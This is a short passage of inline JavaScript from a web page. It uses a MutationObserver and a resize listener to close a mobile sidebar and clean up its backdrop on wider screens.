            if (!html.classList.contains('sidebar-enable')) {
                cleanupMobileBackdrops();
            }
        });
        observer.observe(html, { attributes: true, attributeFilter: ['class'] });

        window.addEventListener('resize', function () {
            if (window.innerWidth > 1140) {
                html.classList.remove('sidebar-enable');
                cleanupMobileBackdrops();
            }
        });
    });
</script>